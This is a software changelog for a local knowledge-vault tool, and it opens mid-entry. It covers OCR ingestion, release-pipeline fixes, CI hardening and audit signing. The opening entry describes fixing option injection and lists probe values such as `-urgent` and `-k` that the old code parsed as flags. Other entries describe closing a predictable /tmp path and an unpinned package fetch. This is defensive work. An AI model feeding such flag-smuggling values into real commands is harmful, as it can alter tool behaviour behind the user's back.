  Every untrusted value now goes last, behind `--`. Probed against the real
  parser: `-urgent`, `--draft`, `-k` and `-Q3-pricing` all exit 2 on the old
  form, while `-- FW: Q3 pricing` parses fine either way, because argparse
  lets through any argument containing a space — probing with the spaced
  subject alone would have shown a fix that fixes nothing.

### Changed
- **Every CI job now has a time limit.** Ten jobs across nine workflows set no
  `timeout-minutes` and inherited GitHub's 360-minute default. The values are
  sized from the last 60 runs' measured per-workflow maxima — each at least
  ten times its own worst real run — so a slow day cannot fail a job while a
  wedged one dies in minutes. The SBOM artifact also gains
  `retention-days: 14`, having held 90 days of per-run snapshots for no reader.
- **The mcpb build no longer fetches an unpinned package on the release host.**
  `npx --yes @anthropic-ai/mcpb` ran while that host holds the PyPI, npm and
  git credentials. `tools/check_workflow_supply_chain.py` already forbids this
  class; it just never looked outside `.github/workflows/`. Pinned to 2.1.2.
- **The ingest bridge outgrew the ratchet where nothing was staged to notice.**
  `tools/cos_ingest_bridge.py` reached 1325 LOC and its test 3191, both past
  the limits and neither baselined — the ratchet judges only STAGED files, so
  15 commits of growth passed every gate. Split into five descriptive siblings
  in house style, with the 91-line design-collapse docstring kept verbatim on
  the facade. Test bodies are byte-verbatim: 76 top-level names before, the
  same 76 after.
- **`E722` (bare `except:`) joins the ruff select** at zero existing
  violations — it costs nothing today and only stops a regression. The config
  records why the other three "agent slop" rules stay out, because the
  measurement is the useful part.
- **`eval/bulk_link_control.py` no longer copies the index to a fixed name in
  the shared temp directory.** That copy IS the index, MNPI included; on a
  shared-`/tmp` host a predictable path is both a disclosure and a
  symlink-write target. Uses `mkdtemp` now.

### Added
- **ADR 0010 — the deliverables shelf lives outside the vault.** The reasoning
  existed only under `_plans/`, which is gitignored, so the decision was on
  one disk and nowhere in history. `scan_vault` is the only whole-vault
  walker, so a shelf outside the tree is excluded from retrieval STRUCTURALLY
  rather than by a rule a future walker could forget. `CONTEXT.md` gains the
  language: deliverable, shelf, and the three states a shelf file can be in.

## [0.20.23] — 2026-08-20
### Fixed
- **A script emitting `type: proposal` daily was counted as 22 sources
  awaiting notes.** ENF-06 decides "operational" by `type:`, and deliberately
  keeps `proposal`/`report`/`analysis`/`review` out of that set because what
  decides is the subject, not the author. That reasoning is right and is not
  weakened. The gap it left is narrower: when `_log_rotation.py` emits
  `type: proposal` once a day, type is the only signal and it says "keep". The
  new `emitter_output` exclusion is ORTHOGONAL rather than a wider type list —
  the file's own frontmatter must SAY a program produced it (`proposed_by:`/
  `generated_by:` whose value IS a program path, or `provenance:` literally
  beginning `Generated by <program>`). It is counted under its own reason, and
  `brain health-report` now renders the unlinked-sources exclusions per reason
  instead of one aggregate, which is what makes a newly added exclusion class
  visible at all. On the reference vault: `unlinked_sources` 98 → 73, 25
  excluded. **The anchoring is load-bearing and measurement is what found it:**
  a looser rule matching any of those keys that merely MENTIONS a `.py` caught
  27, and two of the extra were a `type: decision-draft` and a
  `type: skill-patch` whose prose provenance names the scanner that informed
  them. Both are pinned as known negatives; loosening the pattern fails them.
- **The parallel release suite never ran in the release.** `ae6efb1` gave the
  pipeline AGENTS.md §8's parallel invocation (`-n 8 --dist loadfile --timeout
  300`), measured against the repo's own `.venv`. But the pipeline runs under
  whichever interpreter has pytest+build+twine — on this host
  `~/.brainiac/venv`, which carries bare pytest — so the phase aborted in three
  seconds with `unrecognized arguments: -n --dist --timeout`. It had been
  broken in the SHIPPING context since it landed, because no release ran in
  between to exercise it. The flags are now probed for and the phase degrades
  to sequential when the plugins are absent, saying so in its summary and in
  the evidence transcript — a missing test accelerator must not block a
  release, but running slow in silence is a regression wearing a pass.
- **A suite that never started reported a blank error.** pytest writes startup
  failures (unrecognised arguments, collection errors, missing plugins) to
  stderr, and `pytest_failure_summary` read only stdout — so the phase printed
  `test suite failed in the tag worktree:` with nothing after the colon. It now
  reads both streams and never returns an empty summary.

### Changed
- **The release pipeline no longer publishes npm — the tag push does, and it
  publishes better.** `npm-publish.yml` has published `brainiac-install` from
  CI over OIDC trusted publishing since v0.20.11: ~25 seconds, no credential,
  SLSA provenance attached. But the pipeline's own npm phase ran BEFORE the
  tag push, so it always won the race and the workflow found nothing to do.
  That cost an npm session token that expires every two hours (it broke the
  v0.20.22 run and cost a resume), and it shipped three releases with the
  provenance stripped — `npm view brainiac-install@<v> _npmUser.name` reads
  `GitHub Actions` for 0.20.11 and `autopsias` for 0.20.19/0.20.21/0.20.22,
  with no attestation on any of the three. GitHub also removes direct publish
  from 2FA-bypass tokens in January 2027, so the hand path had a deadline.
  The phase is gone; what it did that was actually verification is kept
  (`npm_pack_smoke` packs the exact tarball and runs it BEFORE the push, since
  an npm version is permanent), the public-git gate now states that the push
  publishes npm, and `phase_post_verify` waits for the registry and fails
  naming the workflow re-fire command. Phase numbers are derived from `PHASES`
  now instead of hand-written, which is what would otherwise have silently
  misnumbered the six phases after the one removed.
- **`install.sh` / `install.ps1` install on a machine with no Python.** Both
  hard-failed with "install Python 3.9+ first", even on the default path,
  where Python is only needed for the `pip --user` last resort and the `--dev`
  editable venv — uv and pipx each manage their own interpreter. `npx
  brainiac-install`, the path that looked like it covered that case, only
  printed the same advice. uv closes it properly: a self-contained binary that
  needs no Python and can fetch a managed CPython. With neither a usable
  `python3` nor uv present, the installers now fetch uv (visibly, saying so
  first) and install through it with `--python 3.12`. `--no-uv-bootstrap` /
  `-NoUvBootstrap` forbids the download and names both fixes instead. A
  machine that already has a good interpreter is unaffected — `--python` is
  passed only on the bootstrap path.
- **The install docs stopped telling people to install Python first.** The
  README's by-hand section led with `npx brainiac-install`, which needs Node
  **and** a Python toolchain, and framed the shell script as the "no `uv`?"
  fallback; it is now the path that needs nothing, and the npx caveat is
  stated. `docs/install/LLM-INSTALL.md` — the page an assistant is told to
  follow verbatim — explicitly says the stale advice is stale, so an agent
  reading it does not re-issue it. The npm package's own README says plainly
  that it cannot help a machine without Python and points at the shell
  installer. `publish-release` (the skill that drives a release) dropped from
  five gated acts to four, lost its `npm whoami` preflight and its npm-2FA
  relay instructions, and now requires the decision card to state that the
  `public-git` push is what publishes npm.

## [0.20.22] — 2026-08-20
### Fixed
- **A failed extraction could never be retried — 20 documents were lost in
  place.** The ingest pipeline's duplicate check keyed on the ORIGINAL
  binary's sha256 and ran BEFORE extraction, so an image whose OCR produced
  the `[no text detected]` stub was recorded in the manifest forever: every
  re-drop of the same file filed as a duplicate of its own failure. The check
  now reads the existing note first (`pipeline_duplicates.py`) — a prior
  extraction that failed lets the retry re-extract, and a retry that fails
  AGAIN files as the duplicate it is, never a second stub. On the reference
  vault this recovered 20 image-only sources (616–4,199 chars each) that had
  sat uncitable behind their stubs.
- **Publishing is not deploying — the release pipeline now finishes the
  job.** v0.20.20 and v0.20.21 both shipped while this host kept staging
  0.20.19 into every Cowork workspace: the pipeline ended at "published", the
  Linux-binary rebuild was a separate script whose failure `release.py`
  downgrades to a warning, and `brain update` was a third step nobody owned.
  The pipeline gains a final `deploy` phase: stale ELF version stamps trigger
  the rebuild and stamps still wrong after it FAIL the phase (never a
  warning); `brain update` runs; any non-plugin-store surface left stale
  fails; the one genuinely manual residual (the Desktop/Cowork plugin store,
  which has no external CLI) is printed as `RESIDUAL (owner):`, never
  dropped. `brain alerts` gains the matching `staging:stale` key — pure file
  reads comparing staged workspace versions against the running engine — so
  a host that skipped the deploy hears about it at every session start.

### Added
- **The repo has its first linter.** ruff, correctness-only (pyflakes `F` +
  `E9`): three crash-on-execution call sites in the mutation-evidence
  builder, a shadowed `SHINGLE_W`, and doubled facade imports all predated
  it. `F401`/`F403`/`F405` are deliberately off — the measured reason is in
  `pyproject.toml`: the autofix's 474 removals broke the facade import graph.
  Enforced as a pre-commit hook (22 ms measured) and a CI backstop whose
  workflow first proves the check can still fail before trusting its
  all-clear.

### Changed
- **The retirement line is the SUBJECT, not the author (owner ruling
  2026-08-20).** ENF-06's prose implied machine-authored reports were
  retirable; a hand retirement acting on that took ~100 knowledge documents
  (including a `type: design` architecture note) out of the index, and the
  retrieval golden set — not the invariants — noticed. AGENTS.md §4 now
  states the test: a record of THE VAULT RUNNING may retire; a DOCUMENT
  ABOUT THE WORK stays searchable however it was produced. Chief-of-Staff
  morning briefs are the one named owner exception. A hand retirement must
  classify by subject and show the split BEFORE writing, and retired files
  are MOVED (reinstatement = move back + sync; signatures still cover the
  bytes — 112 documents were reinstated this way with zero audit drift).

## [0.20.21] — 2026-08-19
### Fixed
- **The quarantine trend alerted nightly on files nobody had to look at.** The
  `quarantine` health metric was a recursive file count of the whole
  `inbox/_quarantine/` tree, so it counted everything under `_resolved/` — the
  area a triage session parks already-dispositioned lots in, with their
  `TRIAGE.md` and per-file `.reason.txt` sidecars. On the reference vault that
  was 835 of 841 files: a documented, deliberate retirement of 212 files read
  as +37 % growth against the trailing baseline and fired `trend:quarantine`
  into every session start for four days, while the genuinely pending
  quarantine was five orphan sidecars and a `.DS_Store`. `_count_files` now
  counts PENDING content only (nothing under a `_resolved/` path segment, no
  dotfiles), so the metric measures what its alert claims and a triage session
  no longer creates a fortnight of false alarms.
- **The linking lane had no consumer-side instrument, so a stalled lane and a
  working one looked identical.** `unlinked_sources` counts the backlog, which
  moves for reasons that have nothing to do with the lane (an exclusion-set
  change, a dedup pass), and nothing measured whether the worst-first slice the
  `corpus_invariants` fold writes each night was ever worked. A week of
  guessing followed, including a confident wrong diagnosis that the weekly
  session never read the file. `write_link_lane` now records `consumed_today`
  (how many of the standing slice's candidates left the unlinked population,
  cumulative within the generated day so the hourly fold cannot double-count,
  reset on rollover) into the lane file and `link_lane_consumed` into
  `health-history.jsonl`. A run of zeros while candidates exist is now visible
  instead of inferred.
- **`unreachable_gold` reported three different problems as one number.** Every
  unreached gold document counted the same whether it was absent from the index,
  in the `multi_hop` stratum a single-query sweep structurally cannot reach,
  recoverable by the caller-opt-in variant contract, or a genuine ranking gap.
  The metric now partitions its headline into `absent_from_index` /
  `requires_multi_hop` / `variant_recoverable` / `ranking_gap` — exclusive
  buckets that always sum to the value — and `brain health-report` renders them.
  Same doctrine the link-coverage metric already carried, inverted: "N
  unreachable" must not quietly mean "N including the ones no ranking change can
  fix".
- **`brain doctor` printed a read-not-recomputed metric under a fresh "last run"
  stamp.** The corpus-invariants row listed every metric inline beneath the
  fold's own run date, so `unreachable_gold` — read from a reachability artifact
  produced on a separate, manual cadence — read as measured today when it was
  eight days old. A reader could not tell from the surface, and one did not. Any
  metric carrying its own `generated` date is now stamped with it
  (`unreachable_gold=54@2026-08-10`).
- **A doubled golden set would have made the reachability ratchet alert every
  night.** `unreachable_gold`'s threshold is the best value ever recorded, an
  absolute count — so expanding the golden set (181 → 375 labels) put a fresh,
  correct measurement above a floor recorded on a different denominator, with
  no way for the ratchet to know. The floor now records its label basis
  alongside its value and re-seeds like a first observation when the basis
  changes; an unchanged basis still ratchets and still alerts.
- **Swept machine records outranked substantive documents at the top of the
  weekly linking slice.** The lane sorts worst-first by classification, and a
  workspace sweep stamps its own daily run reports `Restricted` — so three of
  the first four candidates in a 40-item weekly budget were overnight-run logs
  ("nightly ran 05:06 — DEGRADED"), which no honest derived note can be written
  about. Sources carrying both `status: draft` and `provenance.trust: untrusted`
  now sort after trusted sources within their classification band. Membership
  and the metric are untouched — only slice order changes.
- **Every COS ledger append failed under an explicit `--vault` from a foreign
  directory.** `_append_lock_path` resolved its off-mount lock-directory proof
  with no vault: true that the lock KEY needs none (it hashes the ledger path),
  false that the PROOF does, since proving a path is off the VM-visible mount
  resolves the vault root. So `brain --vault <path> maintain` run from anywhere
  that is not itself a vault raised `VaultNotFoundError` out of claims, version
  links, outcomes, defects, demotions and sweep claims alike. Scheduled runs
  never saw it because their wrapper exports `$BRAIN_VAULT`. The vault now
  threads through `_append_jsonl` to the proof.

### Changed
- **The weekly synthesis session works the linking lane FIRST.** It sat last of
  five scopes in a turn-capped session and was reliably starved — measured at
  ~7 of 40 candidates a week against a ~34/week intake, so the backlog grew
  behind a lane that was genuinely switched on and looked healthy from every
  surface. The session is also now required to state its own coverage count
  beside the fold's `consumed_today`, and to say so in one line when it covered
  nothing while candidates existed.
- **The three engine monoliths became packages (tier-4 split).** `core.py`,
  `cos.py` and `index.py` are now packages of focused modules behind
  import-compatible facades, and the COS tool monoliths split the same way
  (`cos_driver_transport.py`, `cos_mutate_*`). No behaviour change is
  intended: the split is mechanical, the full suite covers it, and the three
  quality ratchets pass whole-project with zero blocking violations.

### Added
- **The COS ingestion bridge turns a staged candidate into a proposal, never
  silently.** A candidate the nightly staged used to stop there; the bridge
  carries it into the proposal path with its attachment lane intact, and a
  drop it cannot deliver quarantines loudly instead of disappearing. Six
  adversarial review rounds shaped it, and the design ruling is worth stating
  because a later reader will otherwise try to undo it: the bridge's
  "already delivered" VERDICT was DELETED rather than hardened, because the
  untrusted VM leg could forge it. The bridge now re-proposes every candidate
  every pass and the engine's own replay guard suppresses duplicates —
  authority sits on the side of the boundary that can be trusted with it.
  Gated OFF by default (`COS_INGEST_BRIDGE=1`).

### Fixed
- **A synthesis run that died after writing its notes left them unsigned.**
  The host sign-drain in `brain-synthesis.sh` — which exists precisely because
  the confined session holds no audit key and cannot sign what it writes —
  sat behind `if [ "$RC" -eq 0 ]`. So a guard in front of the fix restored the
  exact gap the fix closes: the 2026-08-19 run worked its whole linking lane,
  then hit the model provider's session limit on its last step and exited 1,
  leaving 11 real notes indexed with no audit-chain entry and the
  `unsigned_notes` invariant regressed off its zero floor. The drain now runs
  whatever the session's exit code was, and the reindex follows the signatures
  rather than the verdict, since a signed note that is not indexed is not
  retrievable. The run's failure is still reported as a failure — signing
  never launders a failed session into a successful one.


## [0.20.19] — 2026-08-18
### Fixed
- **The test suite wrote into every registered live vault.** Running
  `tests/test_doctor.py` and `tests/test_update.py` in one process made
  `update.restage_workspaces` walk the real `~/.brainiac/workspaces.json` and
  stage an 11-byte stub model, the Linux ELFs and the skill bundles into each
  registered vault. Two live vaults lost their embedder that way — a 568 MB
  ONNX replaced by 11 bytes, `INVALID_PROTOBUF` on load — and it surfaced only
  as ordinary test failures. Cause: `test_update.py` binds `workspace_registry`
  once at import and patches THAT object, while `restage_workspaces` re-imports
  it per call; a fixture in `test_doctor.py` dropped the name from
  `sys.modules` and left it dropped, so the re-import built a fresh module the
  patch had never touched and the real reader took over. The fixture now
  RESTORES the module (and strips `tools/` from `sys.path` for its duration),
  and `test_update.py` fails CLOSED to an empty registry for every test in the
  file by patching the SOURCE module, so a re-import copies the stub rather
  than the real reader. Reproduced against a canary vault reachable only
  through a redirected `BRAINIAC_HOME`: 9 failures and a fully staged canary
  before, zero after, in both collection orders.
- **A fold moved a signed note and the audit chain never heard about it.**
  `auto_para` (PAR-01) filed notes with a bare `p.rename()`. The chain is keyed
  on PATH, so one move broke a correctly-signed note in two directions at once:
  `content_drift` reported the old path `missing` (unexplained drift, so the
  health verdict went DEGRADED) and `unsigned_notes` counted the new path as
  never signed — an absolute ratchet, so it regressed and stayed regressed. The
  engine reported a note as unsigned that the same engine had just signed
  through `brain write`. "The next sync reconciles paths" was true of the INDEX
  and false of the CHAIN. The fold now signs the destination BEFORE the rename
  and retires the old path after, and SKIPS the move entirely when it cannot
  sign — a fold that cannot sign must never produce an unsigned note.
- **A crashed `maintain` blocked its vault for two hours.** `maintain.lock` is
  a pidfile that only expired on a `stale_after_seconds` timer and never
  checked whether its holder was alive, so every hourly firing was skipped
  while a dead pid held it — measured at 92 minutes on a live vault, during
  which `brain doctor` went on reporting a corpus-invariant regression that had
  already been repaired. A dead holder is now broken immediately, but only for
  a lock THIS host wrote: the file sits on the Cowork mount and a pid number
  means nothing across machines, and a reused pid looks alive, so the check
  only ever shortens the wait.
- **`brain maintain` crashed instead of reporting.** A skipped run carries no
  `weekday`/`branches_due`, and the human renderer read both unconditionally —
  so the command raised `KeyError('weekday')` in exactly the case it had
  something to say. The `--json` path was unaffected, which is why the nightly
  never surfaced it. The rendering moves to `_render_maintain`, which also
  takes `_main` back under its complexity bound.
- **The auto-update alert announced a version that was no longer running.** It
  reported "auto-updated to 0.20.14" every session for its whole 7-day window
  while 0.20.18 was the running engine: the window bounds how old the MARKER
  may be, and nothing checked that the marker still described reality. An
  `applied` alert now goes quiet once a later version is running, and an
  `available` one once that version is installed. An unreadable version stamp
  still lets the alert through — a fix for noise must not silence a real
  finding.

### Changed
- **AGENTS.md §9 told a Cowork session to refuse the command §9 requires of
  it.** The section opens by requiring `brain --role vm alerts` at every Cowork
  session start and closed by stating that a VM session "never reads or writes"
  `.brain/`, with `inbox.jsonl` and `engine-feedback/` explicitly host-only.
  The shipped code settles it: `vault_alerts` reads `.brain/notify-sent/*.marker`,
  `.brain/memory/inbox.jsonl` and `.brain/engine-feedback/*.md`, and on
  `role=vm` only the two HOST-HOME sources are out of reach — reported under
  `unreachable`, never skipped. Narrowed to what is actually host-only (the
  session-memory files), with the alerts exception stated and the VM's
  never-writes/never-indexed posture kept explicit.


## [0.20.18] — 2026-08-17
### Fixed
- **An ingest could finish and leave its sources unreachable.** The
  `vault-ingestion` skill listed promotion under "What this skill is NOT
  responsible for" and handed it to the `promote` skill, which nothing
  required anyone to run. So capture was allowed to end with sources no note
  cites — reachable only by their own text, absent from the graph, with
  nothing recording why they matter. Measured on a reference vault the same
  day the OCR fix landed: five freshly-read contracts went straight to
  `unlinked_sources` 0 → 5, and the vault sat DEGRADED until the notes were
  written by hand. The skill now carries a MANDATORY Phase 4 on all three
  capture paths — the session that captures a source writes the `brain/` note
  that cites it, before it reports the ingest as done — with the four BAK-04
  rules (bare `[[id]]` in the body, say something the title does not, group
  freely, read the whole source first), a copy-paste checklist, and the VM
  `draft-capture` path for the leg that cannot sign.
- **The obvious verification command was a false-pass generator.** Phase 4
  ships a check, and the first two candidates for it were worse than nothing.
  `brain curate --json` has no `unlinked_sources` field at all and is
  host-broker only. A plain `brain grep "<id>"` tokenizes, so the invented id
  `2026-08-17-a-source-that-does-not-exist` came back LINKED by matching a
  shared date prefix — a check that passes for a source nobody cites. The
  shipped form is `grep --regex "\[\[<id>\]\]"`, which returns UNLINKED on
  that same invented id; and because `brain grep` scans note bodies only, it
  proves the body used the bare form rather than matching a
  `source: "[[raw/<id>]]"` in frontmatter, which makes no graph edge.
- Gotchas records three dated failures from that night, including a document
  whose first 940 lines read as an asset register while it was really
  Schedules 1–4 — the later ones carrying named individuals, dates of birth
  and salaries at the ingest-default `Internal` tier.

## [0.20.17] — 2026-08-17
### Fixed
- **A scanned PDF was quarantined instead of read.** A scan carries a picture
  of its text, not the text, so `extract_text()` returned nothing for every
  page and the handler refused the whole document. Five legal contracts — 157
  pages — sat in one reference vault's `inbox/_quarantine/pdf_no_text_layer/`
  for a day while the vault answered from the one document that happened to
  have a text layer. The handler now reads the page's own embedded raster
  through the same optional local OCR the image handler already used: pypdf
  hands over the image, Pillow decodes it, tesseract reads it. No rasterizer,
  no new system binary, no cloud call. The shared helper moved to
  `handlers/base.py` so there is ONE OCR path, and it now selects its
  traineddata (`eng`/`por`, `$BRAIN_OCR_LANG` overrides) instead of reading a
  Portuguese contract through an English-only model. Measured on the five real
  files: 156 of 157 pages recovered, 302K characters; the leftover page is
  genuinely blank. `$BRAIN_PDF_OCR_MAX_PAGES` (default 400) keeps one
  pathological scan from stalling the hourly nightly. When no OCR engine is
  installed the file still quarantines — fail closed — but the warning now
  NAMES the missing engine, so "install OCR" is distinguishable from "this
  file holds no text".
- **An "encrypted" PDF is usually not locked.** The handler quarantined on
  `reader.is_encrypted` alone. Most corporate PDFs encrypt to carry permission
  flags — no printing, no copying — while the USER password is empty, so every
  viewer opens them without prompting. Three such files were refused in a
  reference vault: a 437-page carve-out report, a 231-page red-flag report and
  a signed 12-page agreement, together 1.5M characters. Ingestion now tries the
  empty user password first, and is deliberately narrow: only
  `PasswordType.USER_PASSWORD` counts. An OWNER-password match would mean
  overriding restrictions on a file the reader cannot open anyway, so it stays
  refused exactly as before, and the warning then says a real password is
  required. The permissions-only note is recorded on the ingested source, not
  only in a quarantine sidecar that is no longer written.
- **A deck can be a scan.** A slide exported as one rendered image carries all
  its text inside that picture, and the pptx handler read text frames and
  tables only — so a two-slide deck comparing five separation scenarios, with
  their costs and timelines, extracted zero characters and was dropped as
  `empty_or_low_text_density`. It now OCRs the pictures on any slide with no
  native text, through the same shared helper. A deck with neither text nor a
  readable picture still quarantines, and the warning distinguishes "OCR read
  nothing" from "no OCR engine installed".
- **A quarantined drop is reported the run it happens.** Three surfaces could
  each have reported the five contracts above and none did. The `maintain`
  daily branch read `added`/`updated`/`deleted` off the sync result and never
  looked at `ingest.quarantined` — it does now, one `action_required` per
  reason carrying the exact remedy. The monthly triage summary burned its
  once-a-month marker on an EMPTY quarantine at 00:07, so files quarantined at
  08:19 could not be reported until the next month — the marker now burns only
  when the summary actually reported something. And the `quarantine`
  health-trend metric returns early on a zero baseline, because a percentage
  off zero is meaningless, which makes a vault's FIRST quarantine — the one
  that matters most — structurally unalertable; that is left as it stands and
  pinned by a test, since the per-run report is what catches it.

### Added
- **`brain doctor` gates on refused documents and on a host that cannot read
  one.** Two new per-vault/per-host rows, checked on every health readout and
  at the end of every install, neither depending on the nightly having fired.
  *Quarantined drops* counts documents sitting in `inbox/_quarantine/` and
  gates on any of them, naming each recoverable bucket's own cause in the
  remediation; anything under a hand-triaged `_resolved/` subtree is excluded
  and reported separately as triaged, so a vault with 522 written-up
  dispositions does not show a permanently-red row that people learn to
  ignore. *Ingestion capability* reports every extraction handler plus the
  local OCR engine and its traineddata, and gates when OCR is absent — while
  it is, every scanned PDF and every picture-only deck is refused and the
  vault looks perfectly healthy from outside.
- **An `[ocr]` extra, installed by default.** `install.sh` and the
  `brainiac-update` skill now request `brainiac-cli[mcp,ocr]`, so a fresh
  install carries the pytesseract binding and a channel reinstall does not
  drop it. ADR-0003 still keeps it out of the CORE dependencies — it is a
  binding to a system binary — and the `tesseract` package itself remains a
  system install, which the new doctor row names when it is missing.

## [0.20.16] — 2026-08-17
### Fixed
- **The built-in Portuguese profile shipped without a single article, so
  ordinary Portuguese prose classified as `unknown`.** `pt` carried 24 words,
  none of them `o`/`os`/`um`/`em`/`da`/`na`/`ao`, and the cross-profile
  disjointness rule then took `de`/`que`/`para`/`como` as well — leaving 16
  words, no article among them. Spanish kept its articles (`el`, `los`,
  `las`, `del`); Portuguese had none to keep. Measured on the reference
  vault: a contract clause and a whole board-minute paragraph both scored
  **zero** and classified `unknown`. Because `census()` computes `classified`
  by excluding `unknown`, such notes counted toward no language at all, `pt`
  could never reach `MIN_NOTES_PER_LANGUAGE`, and a vault could fill up with
  Portuguese while reporting itself monolingual English — silently switching
  OFF AGENTS.md §5's variant contract, and with it the BM25 leg those
  cross-language queries most need. Semantic retrieval was never affected
  (bge-m3 matches across languages). `pt` now carries its articles,
  contractions, auxiliaries and adverbs; `es` gains its own gaps. Reference
  vault: `pt` 363 → 442 notes, and `unknown`/`es` notes with Portuguese
  bodies (`aprovacoes`, `reuniao-retail-…`) now read `pt`.
- **A one- or two-letter token is now discarded when it is ALL-UPPERCASE.**
  Admitting Portuguese's short articles is what makes the language
  detectable, and is also what collides with the acronyms real notes are full
  of. Measured across 1,833 unambiguously-English notes: `OS` (470 hits),
  `N/A`, `UN`, `LA`, and `EN`/`ES` from `(EN summary)` and `lang="en"`. The
  test is `isupper()` and not `islower()` on purpose — a sentence-initial
  `In`/`El` is Title case, not shouting, and rejecting it cost three English
  notes their classification and Spanish its leading `El`. Spanish `y` was
  excluded from the profile outright, for the one reason no case rule can
  address: 14,111 hits from *lowercase* `overflow-y` / `translateY` in Marp
  deck CSS, enough to outscore English on its own decks.
  Reference-vault effect, every move inspected: 72 notes carrying an English
  summary beside a `(PT, verbatim)` quote now read `pt` or tie to `unknown`
  (a tie is honest — nothing is rounded into English), 8 genuinely Portuguese
  notes move off `unknown`/`es`, and 3 wikilink-list stubs whose only English
  signal was the acronym `IT` counted as the pronoun `it` now read `unknown`.
  `brain.chunk.detect_language` keeps its separate word lists untouched — it
  feeds embed input, and changing it would move every vector.

## [0.20.15] — 2026-08-17

### Changed
- **The MCP transport no longer caps retrieval at `Internal`** (owner ruling
  2026-08-17). `brain-mcp` runs on the host, as the owner, over a
  single-owner vault — the CLI's trust context, which has resolved the full
  vault since 2026-07-10 — but it borrowed the VM leg's conservative tier in
  seven places plus the connector stanza. Measured: a search returning
  Internal-only now returns Restricted + Internal + MNPI, 0 withheld. Narrow
  per deployment with `$BRAIN_MAX_EGRESS_TIER`. An UNSET var means the full
  vault; a SET-BUT-UNRECOGNISED one still fails CLOSED to `Internal`, since
  the only reason to set it is to narrow the gate.
- **A vault may raise its own Cowork ceiling** via a staged
  `<vault>/.brain/vm-egress-tier` file, read by the session bootstrap. The
  shipped `role=vm` default is unchanged. It records an owner decision rather
  than enforcing one — the file is on the VM-writable mount, and that limit is
  documented at both sites.
### Fixed
- **Tests could write the developer's live `claude_desktop_config.json`.** The
  new MCP registration is best-effort and never raises, so the drain's own
  tests silently added five servers pointing at pytest tmp dirs. Suite-wide
  guard added; the real path resolver stays reachable for the one test that
  verifies it.

### Added
- **A newly provisioned vault now registers its own Claude Desktop MCP
  server**, named per vault (`brainiac-<workspace>`), merged into the
  existing `mcpServers` map. Without it a vault staged, indexed and
  registered correctly and was still unreachable from the Desktop Chat tab
  and Cowork's MCP-on-host retrieval path.
- **`doctor` flags an MCP server whose vault path no longer exists.** Such a
  server does not fail — `index_dir()` hashes the vault PATH, so it keeps
  answering from whatever index sits at the old hash. Found live: an entry
  five weeks stale, serving 2266 frozen notes against a live 2552.
### Added
- **A client-name gate at COMMIT time** (`tools/check_client_names.py`,
  pre-commit hook `client-names`). A real client name reached six shipped
  `tools/cos_*` files between v0.20.13 and v0.20.14 and only the RELEASE
  contamination scan caught it, a day later — gitleaks finds secrets, not
  client names. Same whole-word fixed-string semantics as
  `publish_release.py`'s scan, over staged files only. Skips with an
  ANNOUNCED message when the external denylist is absent (CI); never
  silently. Verified against the real pre-fix file: it fires on the exact
  leaking line.
### Fixed
- **An empty corpus is no longer counted as an unguarded ingest (ENF-04).**
  The tier guard's `unavailable` meant both "could not run" (a defect) and
  "ran, and the corpus held nothing comparable" (safe — a cross-tier leak
  needs an existing higher-tier near-duplicate, and there was none). Since
  `unguarded_ingests` ratchets against a floor of 0, every brand-new vault's
  FIRST document tripped it: a watchdog firing on the normal case. New
  `no_corpus` status, stamped on the note and counted on its own row, never
  inside `value`. The sentinel it keys on is set only after the index opened
  AND the query succeeded, so a genuine failure can never be silenced —
  pinned by tests in both directions. Pre-split notes keep their
  `unavailable` stamp (`raw/` is immutable) and are classified from their own
  recorded reason.

## [0.20.14] — 2026-08-17
### Added
- **PRV-10 — a Cowork session can now create a whole new vault** (owner
  ruling 2026-08-16: automatic, loudly reported). New VM_ALLOWED verb
  `brain provision-request` stages a plain-file marker
  (`vault/.brain/provision-request.json`); the new host verb
  `brain provision-drain` — also a fold on every registered vault's hourly
  `brain maintain` daily branch — scans registered-workspace parents and
  completes each request: `init --full --apply` (key check + per-vault
  nightly + seeding), local model staging, `sync --publish`, registry
  upsert. Outcome lands beside the marker as `provision-result.json`. The
  vault path derives from the marker's LOCATION, never its contents;
  registered vaults are never re-provisioned; the first vault on a machine
  still needs one host `/brainiac-install`.
### Changed
- **S07 gap closed:** the workspace-registry helper moved into the wheel
  (`brain.workspaces`); `tools/workspace_registry.py` is now a re-export
  shim, so skill imports keep working and the installed engine (and the
  provision drain inside it) no longer needs a checkout to reach it.

## [0.20.13] — 2026-08-16
### Fixed
- **`brain update` ran the OLD code after upgrading the engine underneath
  itself.** Every step after the venv refresh — dist rebuild, workspace
  re-stage, doctor verify — runs from modules already imported into the running
  process, and pip replaces files on disk, never modules in memory. Measured on
  this very cut: the run that installed the ELF-staging leg did not stage the
  ELFs and still reported `ok: true`, while the workspace kept binaries a
  release behind; a second run applied it. `brain/reexec.py` now re-execs once
  (env-guarded) so the rest of the chain IS the version just installed.
- **`/brainiac-update` named `$HOME/brainiac` as the checkout.** On a host with
  more than one clone that is the WRONG one — measured here at 0.20.10 against a
  real source at 0.20.13 — and `--engine-src` decides what gets staged into
  every Cowork workspace, so the re-stage ships an old engine and still reports
  every step ok. The step now resolves the checkout BY VERSION against the SSOT.
- Four decayed tests that reported defects which did not exist: an alerts test
  pinned to a hardcoded date that aged out of its 1-day marker window; an
  NFC/NFD characterization test still asserting a limitation ADR-0008 identity
  had already fixed; and two reranker tests that failed on a missing optional
  extra instead of skipping.
- **The Cowork VM binary was never re-staged, and nothing checked its version.**
  `cowork_workspace_install.sh`'s leg (a) is the frozen Linux ELFs; `update.py`'s
  own "(a)" is the PYTHON SOURCE — same letter, different leg. So every
  `brain update` refreshed engine, model and skills while `.brain/bin/` kept
  whatever binary was last staged by hand. Measured 2026-08-16 on the reference
  workspace: a **0.17.0** ELF under a **0.20.12** engine, byte-identical to a
  `dist/` build from 2026-07-13 that no release had ever rebuilt.
  It stayed invisible because `SHA256SUMS` proves a binary is INTACT, never
  CURRENT, and the host cannot execute a Linux ELF to ask its version. It was
  not cosmetic: `cowork_session_bootstrap.sh` symlinks the arch-matched ELF
  OVER the zero-install shim and PATH-prepends it, so a bootstrapped VM session
  ran the old engine — which cannot read the newer snapshot schema and falls
  back to HashEmbedder, querying a real-model index with random vectors and
  raising nothing.

### Added
- **`tools/build_brain_binary_linux.sh`** — builds both Linux ELFs from any host
  with Docker, running the SAME inner `build_brain_binary.sh` per arch so there
  is one build definition. `tools/release.py` now calls it, so the ELF is a
  release artifact like the wheel instead of a hand-built afterthought
  (advisory: a cut from a host without Docker still succeeds, and the two checks
  below make the skip visible rather than silent).
- **A `.version` marker beside each ELF**, written at build time and carried by
  both stagers. Freshness has to be a file the host can read WITHOUT executing
